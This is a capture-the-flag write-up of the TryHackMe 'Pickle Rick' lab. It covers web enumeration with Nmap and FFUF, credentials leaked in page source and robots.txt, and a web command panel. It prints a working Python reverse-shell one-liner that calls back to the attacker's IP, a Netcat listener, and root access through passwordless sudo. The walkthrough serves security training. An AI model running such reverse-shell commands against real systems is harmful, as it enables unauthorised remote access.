# Pickle Rick

## Enumeration

I started with an Nmap scan of the target:

```bash
nmap -sC -sV -O -T4 10.146.168.185
```

The scan found two open TCP ports:

| Port | Service | Detected version |
|---|---|---|
| 22/tcp | SSH | OpenSSH 8.2p1 Ubuntu 4ubuntu0.11 |
| 80/tcp | HTTP | Apache httpd 2.4.41 (Ubuntu) |

The HTTP title was `Rick is sup4r cool`, so I opened the web server in Firefox.

<img src="../images/Pickle-Rick/main.png" width="720" height="350" alt="Target homepage">

## Finding the username in the page source

I opened Firefox Developer Tools and inspected the homepage HTML. There was a comment in the source containing a username:

```html
<!--Note to self, remember username! Username: R1ckRul3s-->
```

I saved `R1ckRul3s` as the username. I still needed the password, so I moved on to discovering other files on the web server.


<img src="../images/Pickle-Rick/dev.png" width="680" alt="Username in page source">

## Finding the password with FFUF

I used FFUF with the SecLists `common.txt` wordlist and checked for HTML, PHP, and TXT files:

```bash
ffuf -u http://10.146.168.185/FUZZ \
  -w /usr/share/seclists/Discovery/Web-Content/common.txt \
  -mc 200 -t 100 -e .html,.php,.txt
```

The scan returned these paths with HTTP 200 responses:

```text
index.html
login.php
robots.txt
```

I opened `robots.txt` in Firefox. It contained the password:

```text
Wubbalubbadubdub
```

I now had the credentials needed to access the portal:

```text
Username: R1ckRul3s
Password: Wubbalubbadubdub
```

<img src="../images/Pickle-Rick/robot.png" width="680" alt="Password in robots.txt">

## Logging in and testing command execution

I opened `login.php` and signed in with the credentials I had found. After logging in, I reached the Rick Portal and opened its **Commands** section.

Before setting up a reverse shell, I tested the Command Panel with:

```bash
whoami
```

I did this while I was still using the browser. It was a quick way to check which Linux account the web application used to run commands. Only after this check did I set up the listener and send the reverse-shell command.


<img src="../images/Pickle-Rick/cmd.png" width="680" alt="Rick Portal Command Panel">

## Getting a reverse shell

On my machine, I started a Netcat listener on port `8001`:

```bash
nc -lvnp 8001
```

I then submitted the following Python reverse-shell command through the portal's Command Panel. I replaced `YOUR_TUN0_IP` with the IP address of my machine on the TryHackMe VPN:

```bash
python3 -c 'import socket,subprocess,os;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect(("YOUR_TUN0_IP",8001));os.dup2(s.fileno(),0); os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);import pty; pty.spawn("/bin/sh")'
```

The Netcat listener received a connection from the target. I checked the current user and listed the files in the working directory:

```bash
id
ls
```

The shell was running as `www-data`:

```text
uid=33(www-data) gid=33(www-data) groups=33(www-data)
```

The current directory was the web root, `/var/www/html`. It contained the first ingredient file, `Sup3rS3cretPickl3Ingred.txt`, as well as `clue.txt` and the website files.

## First ingredient

I read the first ingredient from the web root:

```bash
cat Sup3rS3cretPickl3Ingred.txt
```

The value is hidden here:

```text
flag{hidden}
```

## Fixing the shell interaction

The reverse shell was connected, but I wanted better terminal interaction. I first ran:

```bash
SHELL=/bin/bash script -q /dev/null
```

I then tried to spawn Bash through Python:

```bash
python -c 'import pty; pty.spawn("/bin/bash")'
```

That attempt failed because the target did not have a `python` command available. The system suggested `python3` instead. I pressed `Ctrl + Z` to suspend the foreground Netcat session on my local terminal, then ran:

```bash
stty raw -echo && fg
```

This brought the Netcat session back to the foreground with raw terminal input enabled. After that, I could interact with the shell more comfortably. The commands and terminal output are in the session log.

## Finding the second ingredient

I read the clue file from the web root:

```bash
cat clue.txt
```

The clue said:

```text
Look around the file system for the other ingredient.
```

I followed it by moving up from `/var/www/html` to the filesystem root, then entering `/home`:

```bash
cd ..
cd ..
cd home
ls
```

The directory listing showed `rick` and `ubuntu`. I went into Rick's home directory and listed its contents:

```bash
cd rick
ls
```

There was a file named `second ingredients`. Since the filename contains a space, I used quotes around it when reading the file:

```bash
cat "second ingredients"
```

The second ingredient is hidden here:

```text
flag{hidden}
```

While exploring, I made two small typing mistakes that are visible in my terminal log. I entered `la -la` instead of `ls -la`, then typed `ubintu` instead of `ubuntu`. Both commands returned errors, and I corrected them before continuing.

## Checking privileges as www-data

After finding the second ingredient, I continued checking the system for a way to reach the final one. I confirmed that the shell was still running as `www-data`:

```bash
id
whoami
```

I searched for files with `final ingredient` in their names:

```bash
find / -name *"final ingredient"* 2>/dev/null
```

The search did not return a matching file. I then checked for SUID files:

```bash
find / -perm 4000 2>/dev/null
find / -type f -perm -4000 2>/dev/null
```

The second search listed SUID executables, including `sudo`. I checked the sudo permissions for the current account:

```bash
sudo -l
```

The relevant part of the output was:

```text
User www-data may run the following commands on ip-10-146-168-185:
    (ALL) NOPASSWD: ALL
```

This showed that `www-data` could run any command as any user without entering a password. That was the privilege-escalation path. There was no need to exploit a kernel vulnerability or crack another account's password.

## Getting root and reading the third ingredient

I first mistyped the command as `sudo i`, which returned an error because `sudo` treated `i` as the command to run. I corrected it with:

```bash
sudo -i
```

The prompt changed to `root`, confirming that I had a root shell. I listed the root directory and read the third ingredient:

```bash
ls
cat 3rd.txt
```

The third ingredient is hidden here:

```text
flag{hidden}
```

## Takeaways

- Inspecting the HTML source revealed a username that was not shown on the page itself.
- FFUF found `login.php` and `robots.txt`, which led to the portal and its password.
- The Command Panel allowed operating-system commands to run as `www-data`.
- The clue in the web root pointed me toward `/home/rick` for the second ingredient.
- The `sudo -l` output exposed unrestricted passwordless sudo access for `www-data`, which made `sudo -i` enough to become root.
